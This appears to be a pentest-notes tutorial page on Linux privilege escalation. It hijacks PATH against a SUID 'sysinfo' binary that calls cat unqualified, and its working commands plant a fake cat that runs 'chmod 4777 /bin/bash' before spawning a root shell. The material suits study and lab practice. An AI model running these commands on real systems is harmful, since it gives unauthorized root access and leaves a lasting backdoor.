---
title: "SUID sysinfo and cat PATH Hijacking | Linux Privilege Escalation"
description: Exploit privileged binaries that invoke cat without an absolute path.
icon: route
layout:
  title:
    visible: true
---

# sysinfo PATH Hijacking

## What It Is

PATH hijacking affects privileged binaries that invoke commands without absolute paths. If an attacker controls a directory earlier in `PATH`, the process can run the attacker's replacement command.

This example targets a SUID binary that runs `cat /proc/cpuinfo`.

## Enumeration

Identify SUID binaries, then inspect their strings for unqualified commands:

```bash
find / -perm -4000 -type f 2>/dev/null
strings /bin/sysinfo
```

<figure><img src="../../.gitbook/assets/image (1735).png" alt="SUID binary enumeration"><figcaption></figcaption></figure>

<figure><img src="../../.gitbook/assets/image (1736).png" alt="Sysinfo SUID binary"><figcaption></figcaption></figure>

<figure><img src="../../.gitbook/assets/image (1737).png" alt="Sysinfo binary strings"><figcaption></figcaption></figure>

The relevant call is `cat /proc/cpuinfo`. Because `cat` has no absolute path, the system resolves it through `PATH`.

## Exploitation

Create a replacement `cat` in a writable directory:

```bash
cat > /tmp/cat <<'EOF'
#!/bin/bash
chmod 4777 /bin/bash
EOF
chmod +x /tmp/cat
```

<figure><img src="../../.gitbook/assets/image (1738).png" alt="Malicious cat executable"><figcaption></figcaption></figure>

Place `/tmp` first in `PATH` and trigger the SUID binary:

```bash
export PATH=/tmp:$PATH
/bin/sysinfo
```

<figure><img src="../../.gitbook/assets/image (1740).png" alt="Modified PATH variable"><figcaption></figcaption></figure>

<figure><img src="../../.gitbook/assets/image (1739).png" alt="SUID binary execution"><figcaption></figcaption></figure>

The replacement sets the SUID bit on `/bin/bash`. Start Bash while preserving its effective UID:

```bash
/bin/bash -p
```

<figure><img src="../../.gitbook/assets/image (1741).png" alt="Root shell"><figcaption></figcaption></figure>

Validate the elevated shell:

```bash
id
```
